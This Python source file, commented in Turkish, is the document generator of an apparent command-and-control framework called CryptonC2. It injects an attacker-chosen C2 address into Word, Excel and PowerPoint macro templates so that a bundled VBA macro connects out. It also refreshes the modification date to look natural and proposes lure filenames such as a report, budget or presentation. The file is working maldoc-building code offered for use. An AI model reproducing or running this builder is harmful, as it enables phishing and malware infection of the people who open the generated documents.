# -*- coding: utf-8 -*-
"""
CryptonC2 - Makro Dokuman Uretici (docgen)
Word/Excel/PowerPoint makro dokumanlarini ozel C2 adresiyle uretir.
Saf standart kutuphane - ek kurulum gerektirmez.

Yontem: repo icindeki Office ile uretilmis gercek .docm/.xlsm/.pptm
sablonlari acilir, docProps/custom.xml icine "CryptonC2" ozelligi
enjekte edilir (VBA makrosu bu ozellikten C2 adresini okur) ve
yeni dosya yazilir. vbaProject.bin degismez -> makro her dosyada
calisir, hangi C2'ye baglanacagi dokumana gomulur.
"""

import os
import re
import zipfile
from datetime import datetime, timezone

CUSTOM_XML = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/custom-properties" xmlns:vt="http://schemas.openxmlformats.org/officeDocument/2006/docPropsVTypes">
<property fmtid="{D5CDD505-2E9C-101B-9397-08002B2CF9AE}" pid="2" name="CryptonC2"><vt:lpwstr>{url}</vt:lpwstr></property>
<property fmtid="{D5CDD505-2E9C-101B-9397-08002B2CF9AE}" pid="3" name="CryptonTag"><vt:lpwstr>Crypton Security Assessment</vt:lpwstr></property>
</Properties>
"""

CT_OVERRIDE = ('<Override PartName="/docProps/custom.xml" '
               'ContentType="application/vnd.openxmlformats-officedocument.'
               'custom-properties+xml"/>')

RELS_ENTRY = ('<Relationship Id="rIdCustomProps" '
              'Type="http://schemas.openxmlformats.org/officeDocument/2006/'
              'relationships/custom-properties" Target="docProps/custom.xml"/>')


def _build_custom_xml(url):
    return CUSTOM_XML.replace("{url}", url.replace("&", "&amp;"))


def _ensure_content_types(data):
    if b"docProps/custom.xml" in data:
        return data
    return data.replace(b"</Types>",
                        CT_OVERRIDE.encode() + b"</Types>")


def _ensure_root_rels(data):
    if b"custom-properties" in data:
        return data
    return data.replace(b"</Relationships>",
                        RELS_ENTRY.encode() + b"</Relationships>")


def _touch_core(data):
    """Documun son degistirilme tarihini gunceller (dogal gorunum)."""
    now = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
    txt = data.decode("utf-8", errors="replace")
    txt = re.sub(r"(<dcterms:modified[^>]*>)[^<]*(</dcterms:modified>)",
                 r"\g<1>" + now + r"\g<2>", txt)
    return txt.encode("utf-8")


def generate(template_path, out_path, c2_url):
    """Sablonu acar, CryptonC2 ozelligini enjekte eder, cikti yazar."""
    src = zipfile.ZipFile(template_path, "r")
    names = src.namelist()
    had_custom = "docProps/custom.xml" in names
    out = zipfile.ZipFile(out_path, "w", zipfile.ZIP_DEFLATED)
    try:
        for item in src.infolist():
            data = src.read(item.filename)
            if item.filename == "docProps/custom.xml":
                data = _build_custom_xml(c2_url).encode("utf-8")
            elif item.filename == "[Content_Types].xml":
                data = _ensure_content_types(data)
            elif item.filename == "_rels/.rels":
                data = _ensure_root_rels(data)
            elif item.filename == "docProps/core.xml":
                data = _touch_core(data)
            out.writestr(item, data)
        if not had_custom:
            out.writestr("docProps/custom.xml",
                         _build_custom_xml(c2_url).encode("utf-8"))
    finally:
        src.close()
        out.close()
    return out_path


TEMPLATES = {
    "word": "template.docm",
    "excel": "template.xlsm",
    "powerpoint": "template.pptm",
}

SUGGESTED_NAMES = {
    "word": "Crypton_Rapor.docm",
    "excel": "Crypton_Butce.xlsm",
    "powerpoint": "Crypton_Sunum.pptm",
}


def make_payload(kind, c2_url, out_dir="payloads", filename=None):
    """kind: word|excel|powerpoint -> uretilen dosyanin yolunu dondurur."""
    base = os.path.dirname(os.path.abspath(__file__))
    template = os.path.join(base, "templates", TEMPLATES[kind])
    if not os.path.exists(template):
        raise FileNotFoundError(f"Sablon bulunamadi: {template}")
    os.makedirs(out_dir, exist_ok=True)
    if not filename:
        filename = SUGGESTED_NAMES[kind]
    if not filename.lower().endswith((".docm", ".xlsm", ".pptm")):
        ext = {"word": ".docm", "excel": ".xlsm",
               "powerpoint": ".pptm"}[kind]
        filename += ext
    out_path = os.path.join(out_dir, filename)
    generate(template, out_path, c2_url)
    return out_path
